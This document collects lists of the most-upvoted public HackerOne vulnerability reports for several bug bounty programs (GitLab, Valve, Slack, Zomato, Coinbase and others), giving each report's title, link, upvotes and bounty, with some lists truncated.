1. [XSS - main page - search[user_id] parameter](https://hackerone.com/reports/477771) to OLX - 135 upvotes, $0
2. [[Critical] Delete any account ](https://hackerone.com/reports/158872) to OLX - 112 upvotes, $0
3. [SQL Injection on https://www.olx.co.id](https://hackerone.com/reports/639876) to OLX - 71 upvotes, $0
4. [web cache deception in https://tradus.com lead to name/user_id enumeration and other info](https://hackerone.com/reports/537564) to OLX - 59 upvotes, $0
5. [SQL Injection https://www.olx.co.id](https://hackerone.com/reports/446293) to OLX - 48 upvotes, $0
6. [Reflected XSS on https://www.olx.co.id/iklan/*.html via "ad_type" parameter](https://hackerone.com/reports/630265) to OLX - 35 upvotes, $0
7. [XSS inside HTML Link Tag](https://hackerone.com/reports/504984) to OLX - 29 upvotes, $0
8. [Public Vulnerable Version of Confluence https://confluence.olx.com](https://hackerone.com/reports/207013) to OLX - 29 upvotes, $0
9. [Reflected XSS in www.olx.co.id](https://hackerone.com/reports/639796) to OLX - 27 upvotes, $0
10. [Able to list user's public name, username, phone number, address, facebook ID...](https://hackerone.com/reports/167206) to OLX - 19 upvotes, $0
11. [Search Page Reflected XSS on sharjah.dubizzle.com through unencoded output of GET parameter in JavaScript](https://hackerone.com/reports/363571) to OLX - 18 upvotes, $0
12. [Updating and Deleting any Ads on OLX Philippines ](https://hackerone.com/reports/150631) to OLX - 17 upvotes, $0
13. [Cross Site Scripting -\> Reflected XSS](https://hackerone.com/reports/150568) to OLX - 17 upvotes, $0
14. [XSS Reflected at SEARCH \>\>](https://hackerone.com/reports/429647) to OLX - 17 upvotes, $0
15. [Subdomain Takeover (http://docs.olx.ph/ , http://calendar.olx.ph/, http://sites.olx.ph/)](https://hackerone.com/reports/206516) to OLX - 16 upvotes, $0
16. [Reflective XSS at olx.ph](https://hackerone.com/reports/361647) to OLX - 15 upvotes...

---
### Source: tops_by_program

Top reports from GitLab program at HackerOne:

1. [Arbitrary file read via the UploadsRewriter when moving and issue](https://hackerone.com/reports/827052) to GitLab - 1495 upvotes, $20000
2. [Account Takeover via Password Reset without user interactions](https://hackerone.com/reports/2293343) to GitLab - 901 upvotes, $35000
3. [Git flag injection - local file overwrite to remote code execution](https://hackerone.com/reports/658013) to GitLab - 777 upvotes, $12000
4. [Exfiltrate and mutate repository and project data through injected templated service](https://hackerone.com/reports/446585) to GitLab - 756 upvotes, $11000
5. [Stored XSS in Wiki pages](https://hackerone.com/reports/526325) to GitLab - 619 upvotes, $0
6. [Local files could be overwritten in GitLab, leading to remote command execution](https://hackerone.com/reports/587854) to GitLab - 540 upvotes, $12000
7. [RCE when removing metadata with ExifTool](https://hackerone.com/reports/1154542) to GitLab - 504 upvotes, $20000
8. [Project Template functionality can be used to copy private project data, such as repository, confidential issues, snippets, and merge requests](https://hackerone.com/reports/689314) to GitLab - 455 upvotes, $12000
9. [RCE via unsafe inline Kramdown options when rendering certain Wiki pages](https://hackerone.com/reports/1125425) to GitLab - 425 upvotes, $20000
10. [gitlab-workhorse bypass in Gitlab::Middleware::Multipart allowing files in `allowed_paths` to be read](https://hackerone.com/reports/850447) to GitLab - 409 upvotes, $10000
11. [Remote Command Execution via Github import](https://hackerone.com/reports/1679624) to GitLab - 378 upvotes, $33510
12. [RCE via the DecompressedArchiveSizeValidator and Project BulkImports (behind feature flag)](https://hackerone.com/reports/1609965) to GitLab - 367 upvotes, $33510
13. [JSON serialization of any Project model results in all Runner tokens being exposed through Quick Actions](https://hackerone.com/reports/509924) to GitLab - 363 upvot...

---
### Source: tops_by_program

[Back](../README.md)

Top reports from Localize program at HackerOne:

1. [2-factor authentication can be disabled when logged in without confirming account password](https://hackerone.com/reports/783258) to Localize - 136 upvotes, $500
2. [Stored XSS in Name of Team Member Invitation](https://hackerone.com/reports/786301) to Localize - 11 upvotes, $50
3. [The password limit is not set, [DoS].](https://hackerone.com/reports/783356) to Localize - 11 upvotes, $50
4. [CSRF in adding phrase.](https://hackerone.com/reports/7962) to Localize - 10 upvotes, $0
5. [Full Path Disclosure / Info Disclosure in Creating New Group](https://hackerone.com/reports/8090) to Localize - 9 upvotes, $0
6. [Private Project Access Request Invitation Sent Via CSRF ](https://hackerone.com/reports/8226) to Localize - 6 upvotes, $0
7. [XSS & HTML injection](https://hackerone.com/reports/7876) to Localize - 5 upvotes, $0
8. [Sign-up Form CSRF](https://hackerone.com/reports/7865) to Localize - 5 upvotes, $0
9. [XSS in Groups](https://hackerone.com/reports/7868) to Localize - 4 upvotes, $0
10. [XSS in invite approval](https://hackerone.com/reports/7887) to Localize - 4 upvotes, $0
11. [XSS in main page](https://hackerone.com/reports/7882) to Localize - 4 upvotes, $0
12. [Nginx version is disclosed in HTTP response](https://hackerone.com/reports/783852) to Localize - 4 upvotes, $0
13. [XSS in main page (invitation)](https://hackerone.com/reports/7886) to Localize - 3 upvotes, $0
14. [Sensitive file](https://hackerone.com/reports/7968) to Localize - 3 upvotes, $0
15. [HTML/Javascript possible in "Discussion" section of reviews](https://hackerone.com/reports/7897) to Localize - 3 upvotes, $0
16. [Business logic Failure - Browser cache management and logout vulnerability.](https://hackerone.com/reports/7909) to Localize - 3 upvotes, $0
17. [Path Disclosure (Info Disclosure) in  http://www.localize.io](https://hackerone.com/reports/7903) to Localize - 2 upvotes, $0
18. [Apache Documentation](https://ha...

---
### Source: tops_by_program

Top reports from Valve program at HackerOne:

1. [RCE on Steam Client via buffer overflow in Server Info](https://hackerone.com/reports/470520) to Valve - 1251 upvotes, $18000
2. [Getting all the CD keys of any game](https://hackerone.com/reports/391217) to Valve - 598 upvotes, $20000
3. [XSS in steam react chat client](https://hackerone.com/reports/409850) to Valve - 448 upvotes, $7500
4. [Panorama UI XSS leads to Remote Code Execution via Kick/Disconnect Message](https://hackerone.com/reports/631956) to Valve - 406 upvotes, $9000
5. [Modify in-flight data to payment provider Smart2Pay](https://hackerone.com/reports/1295844) to Valve - 374 upvotes, $7500
6. [SQL Injection in report_xml.php through countryFilter[] parameter](https://hackerone.com/reports/383127) to Valve - 344 upvotes, $25000
7. [Malformed .BMP file in Counter-Strike 1.6 may cause shellcode injection](https://hackerone.com/reports/397545) to Valve - 317 upvotes, $2000
8. [Malformed NAV file leads to buffer overflow and code execution in Left4Dead2.exe](https://hackerone.com/reports/542180) to Valve - 261 upvotes, $10000
9. [Unchecked weapon id in WeaponList message parser on client leads to RCE](https://hackerone.com/reports/513154) to Valve - 224 upvotes, $3000
10. [OOB reads in network message handlers leads to RCE](https://hackerone.com/reports/807772) to Valve - 203 upvotes, $7500
11. [RCE on CS:GO client using unsanitized entity ID in EntityMsg message](https://hackerone.com/reports/584603) to Valve - 197 upvotes, $9000
12. [Buffer overrun in Steam SILK voice decoder](https://hackerone.com/reports/1180252) to Valve - 177 upvotes, $7500
13. [[Portal 2] Remote Code Execution via voice packets](https://hackerone.com/reports/733267) to Valve - 165 upvotes, $5000
14. [[Half-Life 1] Malformed map name leads to memory corruption and code execution](https://hackerone.com/reports/402566) to Valve - 162 upvotes, $1500
15. [Malformed .BSP Access Violation in CS:GO can lead to Remote Code Execution](https:...

---
### Source: tops_by_program

Top reports from X / xAI program at HackerOne:

1. [Potential pre-auth RCE on Twitter VPN](https://hackerone.com/reports/591295) to X / xAI - 1234 upvotes, $20160
2. [Bypassing Digits origin validation which leads to account takeover](https://hackerone.com/reports/129873) to X / xAI - 614 upvotes, $0
3. [CRLF injection](https://hackerone.com/reports/446271) to X / xAI - 437 upvotes, $0
4. [Read-only application can publish/delete fleets](https://hackerone.com/reports/1032468) to X / xAI - 398 upvotes, $0
5. [Blind XSS on Twitter's internal Big Data panel at █████████████](https://hackerone.com/reports/1207040) to X / xAI - 355 upvotes, $0
6. [Private list members disclosure via GraphQL](https://hackerone.com/reports/885539) to X / xAI - 343 upvotes, $0
7. [[Urgent] Invalidating OAuth2 Bearer token makes TweetDeck unavailable](https://hackerone.com/reports/210779) to X / xAI - 322 upvotes, $0
8. [Bypass Password Authentication for updating email and phone number - Security Vulnerability](https://hackerone.com/reports/770504) to X / xAI - 285 upvotes, $0
9. [Insufficient OAuth callback validation which leads to Periscope account takeover](https://hackerone.com/reports/110293) to X / xAI - 273 upvotes, $0
10. [Insufficient validation on Digits bridge](https://hackerone.com/reports/168116) to X / xAI - 261 upvotes, $0
11. [XXE on sms-be-vip.twitter.com in SXMP Processor](https://hackerone.com/reports/248668) to X / xAI - 258 upvotes, $0
12. [XSS and Open Redirect on MoPub Login](https://hackerone.com/reports/683298) to X / xAI - 247 upvotes, $1540
13. [XSS via Direct Message deeplinks](https://hackerone.com/reports/341908) to X / xAI - 234 upvotes, $0
14. [Stored XSS on reports.](https://hackerone.com/reports/485748) to X / xAI - 230 upvotes, $700
15. [Periscope android app deeplink leads to CSRF in follow action](https://hackerone.com/reports/583987) to X / xAI - 223 upvotes, $1540
16. [ Github Account hijack through broken link in developer.twitter.com](https://hacker...

---
### Source: tops_by_program

Top reports from GitHub Security Lab program at HackerOne:

1. [Java (Maven): Actually fix the use of insecure protocol to download/upload artifacts](https://hackerone.com/reports/807440) to GitHub Security Lab - 283 upvotes, $4000
2. [[Python] CWE-400: Regular Expression Injection](https://hackerone.com/reports/1196124) to GitHub Security Lab - 72 upvotes, $4500
3. [Initial websocket support for Javascript (SockJS)](https://hackerone.com/reports/854439) to GitHub Security Lab - 67 upvotes, $1800
4. [Java: CWE-749 Unsafe resource loading in Android WebView leaking to injection attacks](https://hackerone.com/reports/1011956) to GitHub Security Lab - 60 upvotes, $2300
5. [[ruby]: ZipSlip/TarSlip vulnerability detection](https://hackerone.com/reports/1914118) to GitHub Security Lab - 57 upvotes, $0
6. [Java/CWE-036: Calling openStream on URLs created from remote source can lead to file disclosure](https://hackerone.com/reports/844327) to GitHub Security Lab - 52 upvotes, $1800
7. [CodeQL query for finding LDAP Injection (CWE-90) vulnerabilities in Java](https://hackerone.com/reports/787113) to GitHub Security Lab - 51 upvotes, $3000
8. [[CPP]: Add query for CWE-805: Buffer Access with Incorrect Length Value using some functions](https://hackerone.com/reports/1864507) to GitHub Security Lab - 43 upvotes, $1800
9. [[Java] CWE-326: Query to detect weak encryption with an insufficient key size](https://hackerone.com/reports/1094343) to GitHub Security Lab - 41 upvotes, $4500
10. [[Java] CWE-555: Query to detect password in Java EE configuration files](https://hackerone.com/reports/1072078) to GitHub Security Lab - 38 upvotes, $1800
11. [[Python] CWE-090: LDAP Injection ](https://hackerone.com/reports/1212273) to GitHub Security Lab - 33 upvotes, $4500
12. [Java (Maven): Use of insecure protocol to download/upload artifacts](https://hackerone.com/reports/767348) to GitHub Security Lab - 33 upvotes, $2300
13. [Java: Fix NashornScriptEngine detection in ScriptEngine query](ht...

---
### Source: tops_by_program

Top reports from Yahoo! program at HackerOne:

1. [Local File Include on marketing-dam.yahoo.com](https://hackerone.com/reports/7779) to Yahoo! - 19 upvotes, $2500
2. [Header injection on rmaitrack.ads.vip.bf1.yahoo.com](https://hackerone.com/reports/6322) to Yahoo! - 16 upvotes, $1000
3. [Cross-site scripting on the main page of flickr by tagging a user.](https://hackerone.com/reports/916) to Yahoo! - 14 upvotes, $2173
4. [XSS Yahoo Messenger Via Calendar.Yahoo.Com ](https://hackerone.com/reports/914) to Yahoo! - 14 upvotes, $677
5. [Store XSS Flicker main page](https://hackerone.com/reports/940) to Yahoo! - 12 upvotes, $1960
6. [REMOTE CODE EXECUTION/LOCAL FILE INCLUSION/XSPA/SSRF, view-source:http://sb*.geo.sp1.yahoo.com/, 4/6/14, #SpringClean](https://hackerone.com/reports/6674) to Yahoo! - 11 upvotes, $3000
7. [Loadbalancer + URI XSS #3](https://hackerone.com/reports/9703) to Yahoo! - 10 upvotes, $0
8. [readble .htaccess + Source Code Disclosure  (+ .SVN repository)](https://hackerone.com/reports/7813) to Yahoo! - 8 upvotes, $250
9. [HK.Yahoo.Net Remote Command Execution](https://hackerone.com/reports/2127) to Yahoo! - 7 upvotes, $1276
10. [Bypass of the Clickjacking protection on Flickr using data URL in iframes](https://hackerone.com/reports/7264) to Yahoo! - 7 upvotes, $250
11. [Information Disclosure ](https://hackerone.com/reports/1091) to Yahoo! - 7 upvotes, $0
12. [From Unrestricted File Upload to Remote Command Execution](https://hackerone.com/reports/4836) to Yahoo! - 6 upvotes, $800
13. [HTML Injection on flickr screename using IOS App](https://hackerone.com/reports/1483) to Yahoo! - 6 upvotes, $800
14. [Directory Traversal ](https://hackerone.com/reports/1092) to Yahoo! - 6 upvotes, $0
15. [SQLi on http://sports.yahoo.com/nfl/draft](https://hackerone.com/reports/1538) to Yahoo! - 5 upvotes, $3705
16. [Java Applet Execution On Y! Messenger](https://hackerone.com/reports/933) to Yahoo! - 5 upvotes, $0
17. [Local file inclusion ](https://hackerone.com/r...

---
### Source: tops_by_program

Top reports from Slack program at HackerOne:

1. [Mass account takeovers using HTTP Request Smuggling on https://slackb.com/ to steal session cookies](https://hackerone.com/reports/737140) to Slack - 864 upvotes, $0
2. [Remote Code Execution in Slack desktop apps + bonus](https://hackerone.com/reports/783877) to Slack - 506 upvotes, $0
3. [XSS vulnerable parameter in a location hash](https://hackerone.com/reports/146336) to Slack - 452 upvotes, $0
4. [URL link spoofing](https://hackerone.com/reports/481472) to Slack - 360 upvotes, $250
5. [AWS bucket leading to iOS test build code and configuration exposure](https://hackerone.com/reports/404822) to Slack - 321 upvotes, $1500
6. [TURN server allows TCP and UDP proxying to internal network, localhost and meta-data services](https://hackerone.com/reports/333419) to Slack - 320 upvotes, $3500
7. [Slack DTLS uses a private key that is in the public domain, which may lead to SRTP stream hijack](https://hackerone.com/reports/531032) to Slack - 168 upvotes, $2000
8. [XSS in gist integration](https://hackerone.com/reports/11073) to Slack - 157 upvotes, $500
9. [Unauthenticated LFI revealing log information](https://hackerone.com/reports/272578) to Slack - 122 upvotes, $0
10. [Stealing xoxs-tokens using weak postMessage / call-popup redirect to current team domain](https://hackerone.com/reports/207170) to Slack - 120 upvotes, $0
11. [Denial of Service via Hyperlinks in Posts](https://hackerone.com/reports/1077136) to Slack - 109 upvotes, $1500
12. [Team members can trigger arbitrary code execution in Slack Desktop Apps via HTML Notifications](https://hackerone.com/reports/816156) to Slack - 105 upvotes, $0
13. [Ability to join an arbitrary workspace by utilizing a proxy to manipulate invite links](https://hackerone.com/reports/1716016) to Slack - 105 upvotes, $0
14. [SSRF via Office file thumbnails](https://hackerone.com/reports/671935) to Slack - 104 upvotes, $4000
15. [Stored XSS on team.slack.com using new Markdown editor ...

---
### Source: tops_by_program

Top reports from Zomato program at HackerOne:

1. [Stealing Zomato X-Access-Token: in Bulk using HTTP Request Smuggling on api.zomato.com](https://hackerone.com/reports/771666) to Zomato - 551 upvotes, $0
2. [[www.zomato.com] SQLi - /php/██████████ - item_id](https://hackerone.com/reports/403616) to Zomato - 314 upvotes, $4500
3. [Improper Validation at Partners Login](https://hackerone.com/reports/990048) to Zomato - 244 upvotes, $2000
4. [[www.zomato.com] CORS Misconfiguration, could lead to disclosure of sensitive information](https://hackerone.com/reports/426165) to Zomato - 232 upvotes, $550
5. [[www.zomato.com] Availing Zomato Gold membership for free by tampering plan id(s) ](https://hackerone.com/reports/511044) to Zomato - 225 upvotes, $0
6. [SQL Injection in www.hyperpure.com](https://hackerone.com/reports/1044716) to Zomato - 221 upvotes, $2000
7. [[www.zomato.com] Blind XSS on one of the Admin Dashboard](https://hackerone.com/reports/724889) to Zomato - 216 upvotes, $750
8. [Information Disclosure through Sentry Instance ███████](https://hackerone.com/reports/697512) to Zomato - 173 upvotes, $750
9. [Solr Injection in `user_id` parameter at :/v2/leaderboard_v2.json](https://hackerone.com/reports/952501) to Zomato - 134 upvotes, $2000
10. [[api.zomato.com] Able to manipulate order amount](https://hackerone.com/reports/512968) to Zomato - 132 upvotes, $0
11. [Able to manipulate order amount by removing cancellation amount and cause financial impact](https://hackerone.com/reports/614523) to Zomato - 125 upvotes, $0
12. [Add upto 10K rupees to a wallet by paying an arbitrary amount](https://hackerone.com/reports/1408782) to Zomato - 117 upvotes, $2000
13. [[Zomato Order] Insecure deeplink leads to sensitive information disclosure](https://hackerone.com/reports/532225) to Zomato - 110 upvotes, $750
14. [[www.zomato.com] Leaking Email Addresses of merchants via reset password feature](https://hackerone.com/reports/293490) to Zomato - 110 upvotes, $0
15. [Avail...

---
### Source: tops_by_program

Top reports from HackerOne program at HackerOne:

1. [Account takeover via leaked session cookie](https://hackerone.com/reports/745324) to HackerOne - 1620 upvotes, $20000
2. [Confidential data of users and limited metadata of programs and reports accessible via GraphQL](https://hackerone.com/reports/489146) to HackerOne - 1028 upvotes, $0
3. [WannaCrypt “Killswitch”](https://hackerone.com/reports/228648) to HackerOne - 808 upvotes, $0
4. [Email address of any user can be queried on Report Invitation GraphQL type when username is known](https://hackerone.com/reports/792927) to HackerOne - 668 upvotes, $0
5. [The /reports/:id.json endpoint discloses potentially sensitive user attributes when reporter summary is present](https://hackerone.com/reports/3000510) to HackerOne - 612 upvotes, $25000
6. [Customer private program can disclose email any users through invited via username](https://hackerone.com/reports/807448) to HackerOne - 587 upvotes, $7500
7. [Server Side Request Forgery (SSRF) via Analytics Reports](https://hackerone.com/reports/2262382) to HackerOne - 510 upvotes, $0
8. [profile-picture name parameter with large value lead to DoS for other users and programs on the platform](https://hackerone.com/reports/764434) to HackerOne - 474 upvotes, $0
9. [How the Bug stole hacking](https://hackerone.com/reports/762510) to HackerOne - 470 upvotes, $0
10. [An attacker can can view any hacker email via  /SaveCollaboratorsMutation operation name ](https://hackerone.com/reports/2032716) to HackerOne - 422 upvotes, $12500
11. [June 2022 Incident Report](https://hackerone.com/reports/1622449) to HackerOne - 421 upvotes, $0
12. [Reflected XSS on www.hackerone.com and resources.hackerone.com](https://hackerone.com/reports/840759) to HackerOne - 385 upvotes, $500
13. [IDOR - Delete all Licenses and certifications from users account using CreateOrUpdateHackerCertification GraphQL query](https://hackerone.com/reports/2122671) to HackerOne - 378 upvotes, $12500
14. [[CVE-2022-...

---
### Source: tops_by_program

Top reports from Coinbase program at HackerOne:

1. [Double Payout via PayPal](https://hackerone.com/reports/307239) to Coinbase - 267 upvotes, $10000
2. [Ethereum account balance manipulation](https://hackerone.com/reports/300748) to Coinbase - 251 upvotes, $10000
3. [ETH contract handling errors](https://hackerone.com/reports/328526) to Coinbase - 200 upvotes, $21000
4. [HTML injection in apps user review ](https://hackerone.com/reports/104543) to Coinbase - 26 upvotes, $200
5. [[buy.coinbase.com]Content Injection](https://hackerone.com/reports/218680) to Coinbase - 23 upvotes, $100
6. [Authentication Issue](https://hackerone.com/reports/176979) to Coinbase - 22 upvotes, $200
7. [Prepopulation of email address and name leaks information provided to other merchants](https://hackerone.com/reports/316290) to Coinbase - 15 upvotes, $250
8. [Stored CSS Injection](https://hackerone.com/reports/315865) to Coinbase - 15 upvotes, $100
9. [XSSI (Cross Site Script Inclusion)](https://hackerone.com/reports/118631) to Coinbase - 13 upvotes, $200
10. [Captcha Bypass in Coinbase SignUp Form](https://hackerone.com/reports/246801) to Coinbase - 13 upvotes, $100
11. [Requestor Email Disclosure via Email Notification](https://hackerone.com/reports/202361) to Coinbase - 13 upvotes, $0
12. [Application error message](https://hackerone.com/reports/147577) to Coinbase - 12 upvotes, $100
13. [Email leak in transcations in Android app](https://hackerone.com/reports/126376) to Coinbase - 11 upvotes, $500
14. [Bypassing 2FA for BTC transfers](https://hackerone.com/reports/10554) to Coinbase - 10 upvotes, $1000
15. [Blacklist bypass on Callback URLs](https://hackerone.com/reports/53004) to Coinbase - 10 upvotes, $100
16. [Coinbase Android Application - Bitcoin Wallet Leaks OAuth Response Code](https://hackerone.com/reports/5314) to Coinbase - 9 upvotes, $1000
17. [Session Issue Maybe Can lead to huge loss [CRITICAL]](https://hackerone.com/reports/112496) to Coinbase - 9 upvotes, $1000
18. [S...

---
### Source: tops_by_program

Top reports from Rockstar Games program at HackerOne:

1. [The return of the ＜](https://hackerone.com/reports/639684) to Rockstar Games - 564 upvotes, $1000
2. [Account Takeover using Linked Accounts due to lack of CSRF protection](https://hackerone.com/reports/463330) to Rockstar Games - 237 upvotes, $0
3. [Stealing Facebook OAuth Code Through Screenshot viewer](https://hackerone.com/reports/488269) to Rockstar Games - 199 upvotes, $0
4. [XSS STORED AT socialclub.rockstargames.com (add friend request from profile attacker)](https://hackerone.com/reports/220852) to Rockstar Games - 193 upvotes, $0
5. [xss on https://www.rockstargames.com/GTAOnline/jp/screens/ ](https://hackerone.com/reports/507494) to Rockstar Games - 157 upvotes, $0
6. [Access to the business emails of Rockstar Support agents through the support platform](https://hackerone.com/reports/1920908) to Rockstar Games - 146 upvotes, $550
7. [Unserialize leading to arbitrary PHP function invoke](https://hackerone.com/reports/210741) to Rockstar Games - 118 upvotes, $0
8. [Stored XSS in Snapmatic + R★Editor comments](https://hackerone.com/reports/309531) to Rockstar Games - 118 upvotes, $0
9. [SocialClub Account Take Over Through Import Friends feature](https://hackerone.com/reports/901728) to Rockstar Games - 115 upvotes, $0
10. [Referer Leakage Vulnerability in  socialclub.rockstargames.com/crew/ leads to FB'S OAuth token theft.](https://hackerone.com/reports/787160) to Rockstar Games - 111 upvotes, $0
11. [CSRF Vulnerability on https://signin.rockstargames.com/tpa/facebook/link/](https://hackerone.com/reports/474833) to Rockstar Games - 102 upvotes, $0
12. [Password and mail address stored unencrypted in memory - Rockstar Game Launcher](https://hackerone.com/reports/1128357) to Rockstar Games - 88 upvotes, $750
13. [Open redirect vulnerability](https://hackerone.com/reports/380760) to Rockstar Games - 83 upvotes, $250
14. [Blind SSRF in emblem editor (2)](https://hackerone.com/reports/265050) to Rockstar...

---
### Source: tops_by_program

Top reports from Automattic program at HackerOne:

1. [Denial of service to WP-JSON API by cache poisoning the CORS allow origin header](https://hackerone.com/reports/591302) to Automattic - 405 upvotes, $0
2. [Stored XSS in wordpress.com](https://hackerone.com/reports/733248) to Automattic - 355 upvotes, $0
3. [IDOR when editing users leads to Account Takeover without User Interaction at CrowdSignal](https://hackerone.com/reports/915114) to Automattic - 199 upvotes, $0
4. [IDOR leads to Edit Anyone's Blogs / Websites](https://hackerone.com/reports/974222) to Automattic - 175 upvotes, $0
5. [Sql injection on docs.atavist.com](https://hackerone.com/reports/1039315) to Automattic - 168 upvotes, $0
6. [SQL Injection Union Based](https://hackerone.com/reports/1046084) to Automattic - 135 upvotes, $0
7. [[intensedebate.com] SQL Injection Time Based On /js/commentAction/](https://hackerone.com/reports/1044698) to Automattic - 128 upvotes, $0
8. [Permanent DoS with one click.](https://hackerone.com/reports/975827) to Automattic - 127 upvotes, $0
9. [Email Verification bypass on signup](https://hackerone.com/reports/1040047) to Automattic - 127 upvotes, $0
10. [Stored XSS vulnerability in comments on *.wordpress.com](https://hackerone.com/reports/707720) to Automattic - 118 upvotes, $0
11. [XSS in Email Input [intensedebate.com]](https://hackerone.com/reports/1037714) to Automattic - 104 upvotes, $0
12. [SQL Injection  intensedebate.com](https://hackerone.com/reports/1069561) to Automattic - 100 upvotes, $0
13. [Stored XSS on app.crowdsignal.com + your-subdomain.survey.fm via Embed Media](https://hackerone.com/reports/920005) to Automattic - 95 upvotes, $0
14. [Woocommerce SQL Injection in WC_Report_Coupon_Usage](https://hackerone.com/reports/3198980) to Automattic - 93 upvotes, $0
15. [IDOR when moving contents at CrowdSignal](https://hackerone.com/reports/915127) to Automattic - 92 upvotes, $0
16. [DOM-Based XSS in tumblr.com](https://hackerone.com/reports/882546) to Auto...

---
### Source: tops_by_program

Top reports from Brave Software program at HackerOne:

1. [Brave Browser Tor Window leaks user's real IP to the external DNS server](https://hackerone.com/reports/1077022) to Brave Software - 280 upvotes, $0
2. [Open redirect due to scanning QR code via brave browser](https://hackerone.com/reports/1946534) to Brave Software - 145 upvotes, $0
3. [Stored XSS in localhost:* via integrated torrent downloader](https://hackerone.com/reports/681617) to Brave Software - 124 upvotes, $0
4. [Null Pointer Dereference by Crafted Response from AI Model](https://hackerone.com/reports/2958097) to Brave Software - 115 upvotes, $100
5. [ Incorrect security UI of files' download source on brave MacOS](https://hackerone.com/reports/2888770) to Brave Software - 86 upvotes, $0
6. [Cookie steal through content Uri](https://hackerone.com/reports/876192) to Brave Software - 78 upvotes, $500
7. [Prompt Injection via GitHub Patch in Brave AI Chat (Leo)](https://hackerone.com/reports/3086301) to Brave Software - 76 upvotes, $0
8. [Local files reading from the web using `brave://`](https://hackerone.com/reports/390013) to Brave Software - 74 upvotes, $0
9. [New XSS vector in ReaderMode with %READER-TITLE-NONCE%](https://hackerone.com/reports/1436142) to Brave Software - 72 upvotes, $1000
10. [SameSite restrictions are lifted, and SameSite:Strict cookie are being sent.](https://hackerone.com/reports/3253725) to Brave Software - 70 upvotes, $500
11. [UXss on brave browser via scan QR Code](https://hackerone.com/reports/1884042) to Brave Software - 68 upvotes, $500
12. [Sending arbitrary IPC messages via overriding Function.prototype.apply](https://hackerone.com/reports/188086) to Brave Software - 53 upvotes, $5300
13. [Lack of quarantine meta-attribute for downloaded files leads to GateKeeper bypass](https://hackerone.com/reports/374106) to Brave Software - 52 upvotes, $0
14. [DNS Leaks when using any VPN Browser extension with Brave Shield enabled](https://hackerone.com/reports/1203842) to Brav...

---
### Source: tops_by_program

Top reports from Node.js third-party modules program at HackerOne:

1. [[http_server] Stored XSS in the filename when directories listing](https://hackerone.com/reports/578138) to Node.js third-party modules - 61 upvotes, $0
2. [Server-Side Request Forgery (SSRF) in Ghost CMS ](https://hackerone.com/reports/793704) to Node.js third-party modules - 42 upvotes, $0
3. [property-expr - Prototype pollution](https://hackerone.com/reports/910206) to Node.js third-party modules - 33 upvotes, $0
4. [[socket.io] Cross-Site Websocket Hijacking ](https://hackerone.com/reports/931197) to Node.js third-party modules - 27 upvotes, $0
5. [Fastify denial-of-service vulnerability with large JSON payloads](https://hackerone.com/reports/303632) to Node.js third-party modules - 25 upvotes, $0
6. [Pixel flood attack cause the javascript heap out of memory](https://hackerone.com/reports/842462) to Node.js third-party modules - 25 upvotes, $0
7. [[Uppy] Internal Server side request forgery (bypass of #786956)](https://hackerone.com/reports/891270) to Node.js third-party modules - 23 upvotes, $0
8. [Server Side Request Forgery in Uppy npm module](https://hackerone.com/reports/786956) to Node.js third-party modules - 22 upvotes, $0
9. [[takeapeek] XSS via HTML tag injection in directory lisiting page](https://hackerone.com/reports/490728) to Node.js third-party modules - 21 upvotes, $0
10. [[seeftl] Stored XSS when directory listing via filename.](https://hackerone.com/reports/665302) to Node.js third-party modules - 20 upvotes, $0
11. [Prototype pollution attack (lodash)](https://hackerone.com/reports/712065) to Node.js third-party modules - 20 upvotes, $0
12. [[glance] Access unlisted internal files/folders revealing sensitive information](https://hackerone.com/reports/490379) to Node.js third-party modules - 19 upvotes, $0
13. [bunyan - RCE via insecure command formatting](https://hackerone.com/reports/902739) to Node.js third-party modules - 17 upvotes, $0
14. [[buttle] Unsafe rendering ...

---
### Source: tops_by_program

Top reports from Acronis program at HackerOne:

1. [SQL Injection in agent-manager](https://hackerone.com/reports/962889) to Acronis - 235 upvotes, $0
2. [bypass sql injection #1109311](https://hackerone.com/reports/1224660) to Acronis - 162 upvotes, $0
3. [IDOR vulnerability (Price manipulation)](https://hackerone.com/reports/1403176) to Acronis - 145 upvotes, $0
4. [Ticket Trick at https://account.acronis.com](https://hackerone.com/reports/999765) to Acronis - 141 upvotes, $0
5. [[oem.acronis.com] Reflected Cross Site Scripting ](https://hackerone.com/reports/2038943) to Acronis - 132 upvotes, $100
6. [Stored XSS in backup scanning plan name](https://hackerone.com/reports/961046) to Acronis - 120 upvotes, $500
7. [IP restriction bypass via X-Forwarded-For header](https://hackerone.com/reports/1224089) to Acronis - 120 upvotes, $250
8. [SQL injection on admin.acronis.host development web service](https://hackerone.com/reports/923020) to Acronis - 117 upvotes, $250
9. [Attacker Can Access to any Ticket Support on https://www.devicelock.com/support/](https://hackerone.com/reports/1124974) to Acronis - 107 upvotes, $0
10. [Rate limit bypass on passport.acronis.work using X-Forwarded-For request header](https://hackerone.com/reports/2627062) to Acronis - 103 upvotes, $250
11. [SQL injection in  https://www.acronis.cz/ via the log parameter](https://hackerone.com/reports/1109311) to Acronis - 100 upvotes, $0
12. [Flash Based Reflected XSS on www.grouplogic.com/jwplayer/player.swf](https://hackerone.com/reports/859806) to Acronis - 88 upvotes, $0
13. [Reflected XSS on http://www.grouplogic.com/files/glidownload/verify.asp](https://hackerone.com/reports/859395) to Acronis - 84 upvotes, $0
14. [ Potential XSS Vulnerability in Acronis Login Callback URL](https://hackerone.com/reports/2611305) to Acronis - 81 upvotes, $0
15. [Delete any user's added Email,Telephone,Fax,Address,Skype via csrf in (https://academy.acronis.com/)](https://hackerone.com/reports/709537) to Acronis ...

---
### Source: tops_by_program

Top reports from QIWI program at HackerOne:

1. [SQL injection on contactws.contact-sys.com in TScenObject action ScenObjects leads to remote code execution](https://hackerone.com/reports/816254) to QIWI - 475 upvotes, $0
2. [Unauthenticated SSRF in jira.tochka.com leading to RCE in confluence.bank24.int](https://hackerone.com/reports/713900) to QIWI - 221 upvotes, $0
3. [Remote Code Execution on contactws.contact-sys.com via SQL injection in TCertObject operation "Delete"](https://hackerone.com/reports/816086) to QIWI - 194 upvotes, $0
4. [MobileIron Unauthenticated RCE on mdm.qiwi.com with WAF bypass](https://hackerone.com/reports/983548) to QIWI - 148 upvotes, $0
5. [SQL injection on contactws.contact-sys.com in TRateObject.AddForOffice in USER_ID parameter leads to remote code execution](https://hackerone.com/reports/816560) to QIWI - 118 upvotes, $0
6. [account takeover https://qiwi.me ](https://hackerone.com/reports/685304) to QIWI - 106 upvotes, $0
7. [account takeover https://idea.qiwi.com/ ](https://hackerone.com/reports/464426) to QIWI - 87 upvotes, $0
